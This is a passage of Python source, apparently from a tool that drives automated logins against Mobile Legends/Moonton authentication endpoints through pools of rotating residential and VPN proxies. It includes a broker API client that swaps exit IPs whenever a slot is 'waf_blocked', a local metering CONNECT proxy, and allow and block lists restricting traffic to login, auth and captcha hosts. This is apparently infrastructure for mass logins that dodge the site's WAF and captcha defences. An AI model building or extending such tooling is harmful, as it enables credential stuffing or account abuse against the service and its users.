        await _METER_PROXY.start()
        out_proxies = [
            _METER_PROXY.register_slot(ru) if sm == 'dataimpulse' else ru
            for ru, sm in zip(raw_proxies, slot_modes)
        ]
        stats['proxy_mode'] = 'hybrid' if has_vpn else 'dataimpulse'
    else:
        if _METER_PROXY is not None:
            await _METER_PROXY.stop()
            _METER_PROXY = None
        out_proxies = list(raw_proxies)
        stats['proxy_mode'] = 'vpn'
    return out_proxies, slot_modes, lease_mode

async def _rotate_metered_slot_now(proxy, reason: str = '') -> bool:
    """Synchronously rotate a metered slot via Induk /rotate and swap _LocalMeteringProxy upstream."""
    mp = globals().get('_METER_PROXY')
    if mp is None or not _is_metered_slot_url(proxy):
        return False
    local_user = (proxy.get('username') or '') if isinstance(proxy, dict) else ''
    if not local_user:
        try:
            sp = urllib.parse.urlsplit(str(proxy))
            local_user = urllib.parse.unquote(sp.username or '')
        except Exception:
            local_user = ''
    if not local_user:
        return False
    api_url = _VPNPOOL_CFG.get('api_url', '')
    api_lid = _VPNPOOL_CFG.get('api_lease_id', '')
    api_tok = _VPNPOOL_CFG.get('api_token', '')
    if not (api_url and api_lid):
        return False
    raw_up = mp.get_upstream_raw(local_user)
    if not raw_up:
        return False
    srv = proxy.get('server', '') if isinstance(proxy, dict) else f"http://127.0.0.1:{mp.port}"
    rot_key = (srv, local_user)
    rot_set = _VPNPOOL_CFG.setdefault('rotating', set())
    if rot_key in rot_set or srv in rot_set:
        return False
    rot_set.add(rot_key)
    try:
        rot_payload = {'lease_id': api_lid, 'proxy': raw_up}
        rot_reason = str(reason or '').strip().lower()
        if rot_reason:
            rot_payload['reason'] = rot_reason
        td_rot = _attach_meter_traffic(rot_payload, mp)
        try:
            code, res = await _gw_api_call(api_url, api_tok, 'POST', '/rotate', rot_payload, timeout_s=20.0)
        except Exception as e:
            _rollback_meter_traffic(td_rot, mp)
            dbg(f"metered rotate {local_user} err: {e}")
            return False
        if code not in (200, 403, 404):
            _rollback_meter_traffic(td_rot, mp)
        if _handle_broker_response_signal(code, res, source='rotate') == 'quota_exceeded':
            return False
        if code == 200 and isinstance(res, dict) and res.get('ok'):
            new_raw = res.get('proxy')
            if isinstance(new_raw, str) and new_raw and mp.update_slot(local_user, new_raw):
                if srv:
                    pk = (srv, local_user)
                    _PROXY_FAILS[pk] = 0
                    _PROXY_WAF_STREAK.pop(pk, None)
                    _PROXY_F010_HITS.pop(pk, None)
                _LIVE_LOGS.append(f" {c(CYAN)}*{W}  {c(CYAN)}DI slot {local_user} rotated ✓{W}")
                return True
        else:
            err_low = str((res or {}).get('error') or (res or {}).get('detail') or '').lower() if isinstance(res, dict) else ''
            if code in (401, 403) or (code == 404 and 'lease' in err_low and 'unknown proxy' not in err_low):
                _VPNPOOL_CFG['api_lease_id'] = ''
                _VPNPOOL_CFG['api_lease_dead'] = True
        return False
    finally:
        rot_set.discard(rot_key)

async def _call_rotate_metered_slot(proxy, reason: str = '') -> bool:
    if reason and 'reason' in inspect.signature(_rotate_metered_slot_now).parameters:
        return await _rotate_metered_slot_now(proxy, reason=reason)
    return await _rotate_metered_slot_now(proxy)

def _load_gw_env(base_dir: str = '') -> dict[str, str]:
    """Read gateway & Induk credentials from process env, then .env / token.env / agent env files."""
    keys = ('UFASPROXY_URL', 'UFASPROXY_TOKEN', 'INDUK_URL', 'AGENT_TOKEN')
    env = {k: os.environ[k].strip() for k in keys if os.environ.get(k, '').strip()}
    root = base_dir or BASE
    cands = [
        os.path.join(root, '.env'),
        os.path.join(root, 'token.env'),
        os.path.join(root, '.agent_state', 'agent.env'),
    ]
    if os.name != 'nt':
        cands.append('/etc/ufasproxy-agent/env')
    for fp in cands:
        if not os.path.isfile(fp):
            continue
        try:
            with open(fp, encoding='utf-8', errors='ignore') as f_env:
                for raw_line in f_env:
                    line = raw_line.strip()
                    if not line or line.startswith('#'):
                        continue
                    if line.startswith('export '):
                        line = line[7:].strip()
                    if '=' not in line:
                        continue
                    k, _, v = line.partition('=')
                    k = k.strip()
                    v = v.strip()
                    if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
                        v = v[1:-1]
                    if k in keys and v and k not in env:
                        env[k] = v
        except Exception:
            pass
    return env

def _gw_api_call_sync(url: str, token: str, method: str, path: str, payload: dict | None = None, timeout_s: float = 45.0) -> tuple[int, dict]:
    base = (url or '').strip().rstrip('/')
    if not base.startswith(('http://', 'https://')):
        raise ValueError(f"Invalid gateway URL: {url!r}")
    target = f"{base}{path if path.startswith('/') else '/' + path}"
    headers = {'Accept': 'application/json', 'User-Agent': 'ufasproxy-agent/1.0'}
    if token:
        headers['Authorization'] = f"Bearer {token}"
    body = None
    if payload is not None:
        body = json.dumps(payload).encode('utf-8')
        headers['Content-Type'] = 'application/json'
    req = urllib.request.Request(target, data=body, headers=headers, method=method.upper())
    try:
        with _GW_DIRECT_OPENER.open(req, timeout=timeout_s) as resp:
            raw = resp.read().decode('utf-8', errors='replace')
            code = getattr(resp, 'status', 200)
    except urllib.error.HTTPError as he:
        code = he.code
        try:
            raw = he.read().decode('utf-8', errors='replace')
        except Exception:
            raw = ''
        try:
            he.close()
        except Exception:
            pass
    try:
        parsed = json.loads(raw) if raw.strip() else {}
    except Exception:
        parsed = {'ok': 200 <= code < 300, 'error': raw[:200]}
    if not isinstance(parsed, dict):
        parsed = {'ok': 200 <= code < 300, 'data': parsed}
    return int(code), parsed

_GW_API_EXEC = None
_GW_CTRL_EXEC = None

async def _gw_api_call(url: str, token: str, method: str, path: str, payload: dict | None = None, timeout_s: float = 45.0) -> tuple[int, dict]:
    global _GW_API_EXEC, _GW_CTRL_EXEC
    from concurrent.futures import ThreadPoolExecutor
    if path in ('/heartbeat', '/release'):
        if _GW_CTRL_EXEC is None:
            _GW_CTRL_EXEC = ThreadPoolExecutor(max_workers=4, thread_name_prefix="gw_ctrl")
        exec_pool = _GW_CTRL_EXEC
    else:
        if _GW_API_EXEC is None:
            _GW_API_EXEC = ThreadPoolExecutor(max_workers=24, thread_name_prefix="gw_api")
        exec_pool = _GW_API_EXEC
    loop = asyncio.get_running_loop()
    return await loop.run_in_executor(exec_pool, _gw_api_call_sync, url, token, method, path, payload, timeout_s)

def _vpnpool_slot_from_proxy(proxy: dict | None) -> int:
    srv = (proxy or {}).get('server', '')
    m = re.match(r'^socks5://10\.200\.(\d+)\.2:1080$', srv)
    return int(m.group(1)) if m else 0

def _maybe_rotate_vpnpool_slot(proxy: dict | None, force: bool = False, reason: str = ''):
    pk = _proxy_key(proxy)
    srv, usr = pk
    slot = _vpnpool_slot_from_proxy(proxy)
    rot_reason = str(reason or '').strip().lower()
    sh = _VPNPOOL_CFG.get('sh', '')
    api_url = _VPNPOOL_CFG.get('api_url', '')
    api_lid = _VPNPOOL_CFG.get('api_lease_id', '')
    is_local = bool(sh and _VPNPOOL_CFG.get('started') and (slot > 0))
    is_api = bool(api_url and api_lid and (pk in _VPNPOOL_CFG.get('proxy_urls', {})))
    if not (is_local or is_api):
        return
    rot_key = pk if is_api else srv
    if rot_key in _VPNPOOL_CFG['rotating'] or srv in _VPNPOOL_CFG['rotating']:
        return
    cd_key = slot if is_local else pk
    now_t = time.monotonic()
    cd = _VPNPOOL_CFG['cooldown']
    if (not force) and now_t < cd.get(cd_key, 0.0):
        return
    _VPNPOOL_CFG['rotating'].add(rot_key)

    async def _rot_bg():
        ok_rot = False
        n502_fail = 0
        done_cd_key = cd_key
        lk = _VPNPOOL_CFG['lock']
        if lk is None:
            lk = asyncio.Lock()
            _VPNPOOL_CFG['lock'] = lk
        p = None
        def _active() -> bool:
            return bool(_VPNPOOL_CFG.get('api_lease_id') == api_lid) if is_api else bool(_VPNPOOL_CFG.get('started'))
        try:
            # Drain active co-workers briefly before killing this tunnel so in-flight sliders/logins aren't cut
            _drain_end = time.monotonic() + (7.0 if is_api else 8.0)
            while (_PROXY_LOAD.get(pk, 0) if is_api else _PROXY_LOAD.get(srv, 0)) > 0 and time.monotonic() < _drain_end and _active():
                await asyncio.sleep(0.3)
            if is_api:
                rot_503 = _VPNPOOL_CFG.setdefault('rot_503', {})
                rot_502 = _VPNPOOL_CFG.setdefault('rot_502', {})
                rot_waf_blk = _VPNPOOL_CFG.setdefault('rot_waf_blk', {})
                port_lbl = srv.rsplit(':', 1)[-1].split('/', 1)[0] if ':' in srv else srv
                code, res = 0, {}
                is_metered_px = _is_metered_slot_url(proxy)
                for _attempt in range(2):
                    if not _active():
                        return
                    full_raw = _VPNPOOL_CFG['proxy_urls'].get(pk, srv)
                    _rot_payload = {'lease_id': api_lid, 'proxy': full_raw}
                    if rot_reason:
                        _rot_payload['reason'] = rot_reason
                    if is_metered_px and _METER_PROXY is not None and usr:
                        _up_raw = _METER_PROXY.get_upstream_raw(usr)
                        if _up_raw:
                            _rot_payload['proxy'] = _up_raw
                    _td_rot = _attach_meter_traffic(_rot_payload)
                    try:
                        code, res = await _gw_api_call(
                            api_url, _VPNPOOL_CFG.get('api_token', ''), 'POST', '/rotate',
                            _rot_payload, timeout_s=195.0,
                        )
                    except asyncio.CancelledError:
                        _rollback_meter_traffic(_td_rot)
                        raise
                    except Exception as _gw_exc:
                        _rollback_meter_traffic(_td_rot)
                        code, res = 0, {'error': f"{type(_gw_exc).__name__}: {_gw_exc}"[:200]}
                    else:
                        if code not in (200, 403, 404):
                            _rollback_meter_traffic(_td_rot)
                    if _handle_broker_response_signal(code, res, source='rotate') == 'quota_exceeded':
                        return
                    if code == 200 and isinstance(res, dict) and res.get('ok'):
                        ok_rot = True
                        rot_503.pop(pk, None)
                        rot_502.pop(pk, None)
                        prev_wb = rot_waf_blk.pop(pk, 0)
                        blk_streak = (prev_wb + 1) if rot_reason == 'waf_blocked' else 0
                        _VPNPOOL_CFG.get('dead_proxies', set()).discard(pk)
                        _VPNPOOL_CFG.get('dead_proxies', set()).discard(srv)
                        if isinstance(_VPNPOOL_CFG.get('dead_until'), dict):
                            _VPNPOOL_CFG['dead_until'].pop(pk, None)
                            _VPNPOOL_CFG['dead_until'].pop(srv, None)
                        _PROXY_FAILS[pk] = 0
                        _PROXY_WAF_STREAK.pop(pk, None)
                        _PROXY_F010_HITS.pop(pk, None)
                        new_raw = res.get('proxy')
                        if is_metered_px and _METER_PROXY is not None and usr and isinstance(new_raw, str) and new_raw:
                            _METER_PROXY.update_slot(usr, new_raw)
                        elif isinstance(new_raw, str) and new_raw:
                            new_p = parse_proxy(new_raw)
                            if new_p:
                                new_pk = (new_p.get('server', ''), new_p.get('username') or '')
                                rot_503.pop(new_pk, None)
                                rot_502.pop(new_pk, None)
                                if rot_reason == 'waf_blocked':
                                    rot_waf_blk[new_pk] = blk_streak
                                else:
                                    rot_waf_blk.pop(new_pk, None)
                                _VPNPOOL_CFG.get('dead_proxies', set()).discard(new_pk)
                                if isinstance(_VPNPOOL_CFG.get('dead_until'), dict):
                                    _VPNPOOL_CFG['dead_until'].pop(new_pk, None)
                                done_cd_key = new_pk
                                if new_pk != pk:
                                    _VPNPOOL_CFG['proxy_urls'].pop(pk, None)
                                    _PROXY_FAILS[new_pk] = 0
                                    _PROXY_WAF_STREAK.pop(new_pk, None)
                                    _PROXY_F010_HITS.pop(new_pk, None)
                                _VPNPOOL_CFG['proxy_urls'][new_pk] = new_raw
                                if _PROXY_BRIDGE is not None:
                                    _PROXY_BRIDGE.refresh_upstream(pk[0], pk[1], new_raw)
                                if isinstance(proxy, dict):
                                    proxy['server'] = new_p['server']
                                    if new_p.get('username'):
                                        proxy['username'] = new_p['username']
                                    else:
                                        proxy.pop('username', None)
                                    proxy['password'] = new_p.get('password') or ''
                            else:
                                _VPNPOOL_CFG['proxy_urls'][pk] = new_raw
                                if rot_reason == 'waf_blocked':
                                    rot_waf_blk[pk] = blk_streak
                        elif rot_reason == 'waf_blocked':
                            rot_waf_blk[pk] = blk_streak
                        _LIVE_LOGS.append(f" {c(CYAN)}*{W}  {c(CYAN)}API slot #{port_lbl} rotated ✓{W}")
                        return
                    if code == 503:
                        n503 = rot_503.get(pk, 0) + 1
                        rot_503[pk] = n503
                        break
                    elif code in (502, 504, 0):
                        if _attempt == 0 and _active():
                            await asyncio.sleep(2.0)
                            continue
                    break
                err_r = (res.get('error') or res.get('detail') or f'HTTP {code}') if isinstance(res, dict) else f'HTTP {code}'
                err_r_low = str(err_r).lower()
                if code in (401, 403) or (code == 404 and 'lease' in err_r_low and 'unknown proxy' not in err_r_low):
                    _VPNPOOL_CFG['api_lease_id'] = ''
                    _VPNPOOL_CFG['api_lease_dead'] = True
                    _LIVE_LOGS.append(f" {c(RED)}!{W}  {c(RED)}ufasproxy lease dead ({code}) — stopping workers{W}")
                elif code == 503:
                    n503 = max(1, rot_503.get(pk, 1))
                    q_s = min(90.0, 35.0 * (2 ** min(max(0, n503 - 1), 1)))
                    dead_set = _VPNPOOL_CFG.setdefault('dead_proxies', set())
                    dead_until = _VPNPOOL_CFG.setdefault('dead_until', {})
                    dead_set.add(pk)
                    dead_until[pk] = time.monotonic() + q_s
                    if not usr:
                        dead_set.add(srv)
                        dead_until[srv] = time.monotonic() + q_s
                    _PROXY_FAILS[pk] = min(_PROXY_FAILS.get(pk, 0), 2)
                    _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}API slot #{port_lbl} unavailable (503) — cooldown {int(q_s)}s{W}")
                else:
                    if code != 503:
                        rot_503.pop(pk, None)
                    if code in (502, 504, 0):
                        n502_fail = rot_502.get(pk, 0) + 1
                        rot_502[pk] = n502_fail
                    else:
                        rot_502.pop(pk, None)
                    _PROXY_FAILS[pk] = min(_PROXY_FAILS.get(pk, 0), 2)
                    _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}API slot #{port_lbl} failed to rotate{W}")
                dbg(f"api rotate slot #{port_lbl} failed ({code}): {err_r}")
                return
            async with lk:
                if not _active():
                    return
                p = await asyncio.create_subprocess_exec(
                    'bash', sh, 'rotate', str(slot),
                    stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
                    start_new_session=(os.name != 'nt'),
                )
                try:
                    await asyncio.wait_for(p.communicate(), timeout=35.0)
                except asyncio.TimeoutError:
                    _kill_pid_tree(p.pid)
                    dbg(f"vpnpool rotate slot {slot} timeout 35s")
                    return
                out_f = _VPNPOOL_CFG.get('out_file', '')
                in_file = True
                if out_f and os.path.isfile(out_f):
                    try:
                        with open(out_f, encoding='utf-8', errors='ignore') as f_p:
                            in_file = any(ln.strip() == srv for ln in f_p)
                    except Exception:
                        in_file = False
                if p.returncode == 0 and in_file:
                    ok_rot = True
                    _PROXY_FAILS[pk] = 0
                    _PROXY_WAF_STREAK.pop(pk, None)
                    _PROXY_F010_HITS.pop(pk, None)
                    _LIVE_LOGS.append(f" {c(CYAN)}*{W}  {c(CYAN)}VPN Pool slot #{slot} rotated ✓{W}")
                else:
                    _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}VPN Pool slot #{slot} failed to rotate{W}")
        except asyncio.CancelledError:
            if p is not None and p.returncode is None:
                _kill_pid_tree(p.pid)
            raise
        except Exception as e:
            dbg(f"vpnpool rotate {cd_key} err: {e}")
        finally:
            if is_api:
                if ok_rot:
                    if rot_reason == 'waf_blocked':
                        _blk_n = (_VPNPOOL_CFG.get('rot_waf_blk') or {}).get(done_cd_key, 1)
                        base_cd = min(30.0, 15.0 * (1.0 + 0.5 * max(0, _blk_n - 1)))
                    elif rot_reason == 'waf':
                        base_cd = 10.0
                    elif rot_reason in ('bad', 'error'):
                        base_cd = 28.0
                    else:
                        base_cd = 45.0
                elif n502_fail >= 2:
                    base_cd = min(30.0, 10.0 * n502_fail)
                else:
                    base_cd = 2.5
            else:
                base_cd = 45.0 if ok_rot else 3.0
            if force:
                cd_s = min(base_cd, 2.0)
            else:
                cd_s = base_cd
            cd[done_cd_key] = time.monotonic() + cd_s
            _VPNPOOL_CFG['rotating'].discard(rot_key)
            _VPNPOOL_CFG['rotating'].discard(srv)
            _VPNPOOL_CFG['rotating'].discard(pk)

    try:
        t_bg = _track_bg_task(_rot_bg())
        _VPNPOOL_CFG['tasks'].add(t_bg)
        t_bg.add_done_callback(lambda _t: _VPNPOOL_CFG['tasks'].discard(_t))
    except RuntimeError:
        _VPNPOOL_CFG['rotating'].discard(rot_key)
        _VPNPOOL_CFG['rotating'].discard(srv)
        _VPNPOOL_CFG['rotating'].discard(pk)
_RUN_SALT = f"{os.getpid() % 0xfff:x}{int(time.time()) % 0xffff:x}"

_STATIC_CACHE_TTL_S = 7 * 86400
_CACHE_DEBOUNCE_S = 15.0
_CACHE_SAVE_TASK: asyncio.Task | None = None

def _load_static_cache(path: str = '') -> int:
    fp = path or CACHE_STATE_FILE
    try:
        st = os.stat(fp)
        if time.time() - st.st_mtime > _STATIC_CACHE_TTL_S:
            try:
                os.unlink(fp)
            except Exception:
                pass
            return 0
        with open(fp, 'rb') as f:
            raw = f.read()
        data = json.loads(zlib.decompress(raw).decode('utf-8')) if raw[:1] != b'{' else json.loads(raw.decode('utf-8'))
        loaded = 0
        for u, item in list(data.items())[:320]:
            if isinstance(item, list) and len(item) == 3:
                _STATIC_CACHE[u] = (int(item[0]), dict(item[1]), base64.b64decode(item[2]))
                loaded += 1
        if loaded > 0:
            try:
                os.utime(fp, None)
            except OSError:
                pass
        return loaded
    except Exception:
        return 0

_CACHE_SAVING = False
_CACHE_SAVE_THREAD_LOCK = threading.Lock()

def _save_static_cache(path: str = '', items=None) -> None:
    global _CACHE_DIRTY
    snap = items if items is not None else list(_STATIC_CACHE.items())[:320]
    if not snap:
        return
    fp = path or CACHE_STATE_FILE
    tmp = f"{fp}.{os.getpid()}.tmp"
    with _CACHE_SAVE_THREAD_LOCK:
        dirty_snap = _CACHE_DIRTY
        try:
            payload = {
                u: [st, hdrs, base64.b64encode(body).decode('ascii')]
                for u, (st, hdrs, body) in snap
            }
            blob = zlib.compress(json.dumps(payload, separators=(',', ':')).encode('utf-8'), 6)
            with open(tmp, 'wb') as f:
                f.write(blob)
            os.replace(tmp, fp)
            _CACHE_DIRTY = max(0, _CACHE_DIRTY - dirty_snap)
        except Exception:
            try:
                if os.path.exists(tmp):
                    os.unlink(tmp)
            except Exception:
                pass

async def _save_static_cache_async() -> None:
    global _CACHE_SAVING
    if _CACHE_SAVING:
        return
    _CACHE_SAVING = True
    try:
        snap = list(_STATIC_CACHE.items())[:320]
        await asyncio.to_thread(_save_static_cache, '', snap)
    finally:
        _CACHE_SAVING = False

def _schedule_static_cache_save(debounce_s: float = _CACHE_DEBOUNCE_S) -> None:
    global _CACHE_SAVE_TASK
    if _CACHE_DIRTY < 1 or _CACHE_SAVING:
        return
    if _CACHE_SAVE_TASK is not None and not _CACHE_SAVE_TASK.done():
        return
    async def _debounced_save():
        global _CACHE_SAVE_TASK
        try:
            if debounce_s > 0:
                await asyncio.sleep(debounce_s)
            if _CACHE_DIRTY >= 1 and not _CACHE_SAVING:
                await _save_static_cache_async()
        except asyncio.CancelledError:
            pass
        finally:
            _CACHE_SAVE_TASK = None
    try:
        _CACHE_SAVE_TASK = _track_bg_task(_debounced_save())
    except RuntimeError:
        pass

_BLOCKED_HOSTS = (
    'api.moba5v5.com',
    'sg-api.mobilelegends.com',
    'google-analytics.com',
    'ssl.google-analytics.com',
    'www.google-analytics.com',
    'googletagmanager.com',
    'facebook.com',
    'connect.facebook.net',
    'doubleclick.net',
    'adservice.google.com',
    'pagead2.googlesyndication.com',
    'www.google.com',
    'accounts.google.com',
    'accounts.youtube.com',
    'clients1.google.com',
    'clients2.google.com',
    'clients3.google.com',
    'clients4.google.com',
    'clients5.google.com',
    'clients6.google.com',
    'mtalk.google.com',
    'safebrowsing.google.com',
    'googleapis.com',
    'optimizationguide-pa.googleapis.com',
    'update.googleapis.com',
    'safebrowsing.googleapis.com',
    'content-autofill.googleapis.com',
    'translate.googleapis.com',
    'gstatic.com',
    'gvt1.com',
    'gvt2.com',
    'edge.microsoft.com',
    'errors.aliyun.com',
    'mmstat.com',
    'retcode.alicdn.com',
    'sngapm.com',
    'thinkingdata.cn',
    'appleid.cdn-apple.com',
    'vk.com',
    'ttwstatic.com',
    'tiktokcdn.com',
    'ibytedtos.com',
    'pki.goog',
    'lencr.org',
    'hotjar.com',
    'clarity.ms',
    'sentry.io',
    'byteoversea.com',
    'tiktok.com',
    '158.177.38.248',
    'dns.google',
    'chrome.cloudflare-dns.com',
    'mozilla.cloudflare-dns.com',
    'googletagmanager.com',
    'googlesyndication.com',
    'doubleclick.net',
    'google-analytics.com',
    'connect.facebook.net',
    'appsflyer.com',
    'adjust.com',
    'branch.io',
    'sentry-cdn.com',
    'analytics.tiktok.com',
    'fonts.googleapis.com',
    'fonts.gstatic.com',
)

def _is_blocked_host_only(host: str) -> bool:
    h = (host or '').strip().strip('[]').rstrip('.').lower()
    if not h:
        return False
    if (
        h.startswith(('arms-retcode', 'ocsp.', 'crl.'))
        or '.arms-retcode' in h
        or h == 'log.aliyuncs.com'
        or h.endswith('.log.aliyuncs.com')
    ):
        return True
    return any(h == bh or h.endswith('.' + bh) for bh in _BLOCKED_HOSTS)

_METERED_ALLOWED_HOSTS = frozenset({
    'mtacc.mobilelegends.com',
    'accountmtapi.mobilelegends.com',
    'mtpassapi.mobilelegends.com',
    'mpass.mobilelegends.com',
    'cdn.web.moontontech.com',
    'g.alicdn.com',
    'o.alicdn.com',
    'aeis.alicdn.com',
    'd.alicdn.com',
    'laz-g-cdn.alicdn.com',
    'sg-captcha.alicdn.com',
    'cf.aliyun.com',
    'acjs.aliyun.com',
    'ynuf.aliapp.org',
})

# Pure static CDN hosts routed directly from the node instead of DataImpulse (with upstream fallback)
_METERED_CDN_DIRECT_HOSTS = frozenset({
    'g.alicdn.com',
    'o.alicdn.com',
    'aeis.alicdn.com',
    'd.alicdn.com',
    'laz-g-cdn.alicdn.com',
    'cdn.web.moontontech.com',
})

def _is_metered_allowed_host(host: str) -> bool:
    """Strict metered-mode allowlist: only login SPA, auth API, and required challenge CDN/API hosts."""
    h = (host or '').strip().strip('[]').rstrip('.').lower()
    if not h or _is_blocked_host_only(h):
        return False
    if h in _METERED_ALLOWED_HOSTS:
        return True
    if h.endswith('.aliyuncs.com') or h.endswith('-captcha.alicdn.com') or h.endswith('.captcha.aliyun.com'):
        return True
    return False

def _is_blocked_url(low_url: str) -> bool:
    try:
        sp = urllib.parse.urlsplit(low_url)
        host = sp.hostname or ''
        if not host:
            return False
        if host == 'api.moba5v5.com' and sp.path.startswith('/r'):
            return True
        return _is_blocked_host_only(host)
    except Exception:
        return False


class _LocalMeteringProxy:
    """Localhost HTTP CONNECT forwarder that enforces TCP-level host blocking and counts exact upstream TX+RX wire bytes."""

    def __init__(self, *, enforce_allowlist: bool = True, allow_cdn_direct: bool = True, track_stats: bool = True) -> None:
        self.port: int = 0
        self.local_pass: str = secrets.token_hex(6)
        self.enforce_allowlist: bool = bool(enforce_allowlist)
        self.allow_cdn_direct: bool = bool(allow_cdn_direct)
        self.track_stats: bool = bool(track_stats)
        self._slots: dict[str, dict] = {}
        self._slot_writers: dict[str, set] = {}
        self._next_idx: int = 1
        self._server: asyncio.AbstractServer | None = None
        self._bridges: dict[int, asyncio.AbstractServer] = {}
        self._tasks: set[asyncio.Task] = set()
        self.tx_bytes: int = 0
        self.rx_bytes: int = 0
        self._reported_tx: int = 0
        self._reported_rx: int = 0
        self._delta_lock = threading.Lock()
        self.host_bytes: dict[str, dict[str, int]] = {}

    @staticmethod
    def _parse_upstream(raw_url: str) -> dict | None:
        p = parse_proxy(raw_url)
        if not p or not p.get('server'):
            try:
                sp = urllib.parse.urlsplit((raw_url or '').strip())
                sch = (sp.scheme or '').lower()
                if sch in ('socks5', 'socks5h', 'socks4', 'socks4a', 'http', 'https') and sp.hostname:
                    def_p = 1080 if sch in ('socks5', 'socks5h', 'socks4', 'socks4a') else (443 if sch == 'https' else 80)
                    h_raw = sp.hostname.strip()
                    h_fmt = f"[{h_raw}]" if ':' in h_raw else h_raw
                    p = {
                        'server': f"{sch}://{h_fmt}:{int(sp.port or def_p)}",
                        'username': urllib.parse.unquote(sp.username) if sp.username is not None else '',
                        'password': urllib.parse.unquote(sp.password) if sp.password is not None else '',
                    }
            except Exception:
                p = None
        if not p or not p.get('server'):
            return None
        u = urllib.parse.urlsplit(p['server'])
        scheme = (u.scheme or 'http').lower()
        host = (u.hostname or '').strip()
        def_port = 1080 if scheme in ('socks5', 'socks5h', 'socks4', 'socks4a') else (443 if scheme == 'https' else 80)
        port = u.port or def_port
        if not host:
            return None
        usr = p.get('username') or ''
        pwd = p.get('password') or ''
        auth_hdr = ''
        if usr or pwd:
            tok = base64.b64encode(f"{usr}:{pwd}".encode('utf-8')).decode('ascii')
            auth_hdr = f"Proxy-Authorization: Basic {tok}\r\n"
        return {
            'scheme': scheme,
            'host': host,
            'port': int(port),
            'user': usr,
            'pass': pwd,
            'auth_hdr': auth_hdr,
            'raw': raw_url,
        }

    async def start(self) -> int:
        if self._server is None:
            self._server = await asyncio.start_server(self._on_client, '127.0.0.1', 0)
            sock = self._server.sockets[0]
            self.port = int(sock.getsockname()[1])
        return self.port

    def register_slot(self, raw_url: str) -> str:
        up = self._parse_upstream(raw_url)
        if not up:
            return raw_url
        su = f"m{self._next_idx}"
        self._next_idx += 1
        self._slots[su] = up
        self._slot_writers.setdefault(su, set())
        return f"http://{su}:{self.local_pass}@127.0.0.1:{self.port}"

    def update_slot(self, local_user: str, new_raw_url: str) -> bool:
        up = self._parse_upstream(new_raw_url)
        if not up or local_user not in self._slots:
            return False
        self._slots[local_user] = up
        for w_obj in list(self._slot_writers.get(local_user) or ()):
            try:
                w_obj.close()
            except Exception:
                pass
        return True

    def refresh_upstream(self, old_srv: str, old_user: str, new_raw_url: str) -> int:
        """Update all local bridge slots still pointing at a rotated gateway upstream and close stale tunnels."""
        target = self._parse_upstream(old_srv)
        if not target:
            return 0
        updated = 0
        for su, cur in list(self._slots.items()):
            if cur.get('scheme') == target.get('scheme') and cur.get('host') == target.get('host') and cur.get('port') == target.get('port') and (not old_user or cur.get('user') == old_user):
                if self.update_slot(su, new_raw_url):
                    updated += 1
        return updated

    def get_upstream_raw(self, local_user: str) -> str:
        rec = self._slots.get(local_user)
        return str(rec['raw']) if rec else ''

    def get_traffic_total(self) -> dict:
        return {'tx': int(self.tx_bytes), 'rx': int(self.rx_bytes)}

    def peek_delta(self) -> dict:
        with self._delta_lock:
            return {
                'tx': max(0, self.tx_bytes - self._reported_tx),
                'rx': max(0, self.rx_bytes - self._reported_rx),
            }

    def commit_delta(self, delta: dict | None) -> None:
        if not isinstance(delta, dict):
            return
        with self._delta_lock:
            self._reported_tx = min(self.tx_bytes, self._reported_tx + max(0, int(delta.get('tx') or 0)))
            self._reported_rx = min(self.rx_bytes, self._reported_rx + max(0, int(delta.get('rx') or 0)))

    def take_delta(self) -> dict:
        with self._delta_lock:
            tx = max(0, self.tx_bytes - self._reported_tx)
            rx = max(0, self.rx_bytes - self._reported_rx)
            self._reported_tx += tx
            self._reported_rx += rx
            return {'tx': tx, 'rx': rx}

    def rollback_delta(self, delta: dict | None) -> None:
        if not isinstance(delta, dict):
            return
        with self._delta_lock:
            self._reported_tx = max(0, self._reported_tx - max(0, int(delta.get('tx') or 0)))
            self._reported_rx = max(0, self._reported_rx - max(0, int(delta.get('rx') or 0)))

    def top_hosts(self, limit: int = 15) -> list[dict]:
        rows = sorted(
            self.host_bytes.items(),
            key=lambda kv: (kv[1]['tx'] + kv[1]['rx'], kv[1]['n']),
            reverse=True,
        )[:max(1, int(limit))]
        return [
            {
                'host': h,
                'tx': int(v['tx']),
                'rx': int(v['rx']),
                'total': int(v['tx'] + v['rx']),
                'n': int(v['n']),
            }
            for h, v in rows
        ]

    async def open_zero_auth_port(self, slot_user: str) -> int:
        """Open a localhost zero-auth HTTP proxy listener bound to `slot_user` (for Chrome --proxy-server)."""
        if slot_user not in self._slots:
            raise ValueError(f"Unknown proxy slot: {slot_user}")
        def _on_bridge_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
            t = asyncio.create_task(self._handle_client(reader, writer, fixed_slot=slot_user))
            self._tasks.add(t)
            t.add_done_callback(self._tasks.discard)
        srv = await asyncio.start_server(_on_bridge_client, '127.0.0.1', 0)
        bport = int(srv.sockets[0].getsockname()[1])
        self._bridges[bport] = srv
        return bport

    def close_zero_auth_port(self, bport: int | None, remove_slot_user: str = '') -> None:
        if bport:
            srv = self._bridges.pop(int(bport), None)
            if srv is not None:
                with contextlib.suppress(Exception):
                    srv.close()
        if remove_slot_user:
            self._slots.pop(remove_slot_user, None)
            for w_obj in list(self._slot_writers.pop(remove_slot_user, ()) or ()):
                with contextlib.suppress(Exception):
                    w_obj.close()

    def _add_tx(self, n: int, host: str = '') -> None:
        if n > 0:
            self.tx_bytes += n
            if host:
                rec = self.host_bytes.get(host)
                if rec is None:
                    rec = {'tx': 0, 'rx': 0, 'n': 0}
                    self.host_bytes[host] = rec
                rec['tx'] += n
            if self.track_stats:
                stats['bytes_tx'] = self.tx_bytes
                stats['bytes_used'] = self.tx_bytes + self.rx_bytes

    def _add_rx(self, n: int, host: str = '') -> None:
        if n > 0:
            self.rx_bytes += n
            if host:
                rec = self.host_bytes.get(host)
                if rec is None:
                    rec = {'tx': 0, 'rx': 0, 'n': 0}
                    self.host_bytes[host] = rec
                rec['rx'] += n
            if self.track_stats:
                stats['bytes_rx'] = self.rx_bytes
                stats['bytes_used'] = self.tx_bytes + self.rx_bytes

    async def _dial_socks5_upstream(
        self, up: dict, t_host: str, t_port: int, host_key: str
    ) -> tuple[asyncio.StreamReader | None, asyncio.StreamWriter | None, bytes | None]:
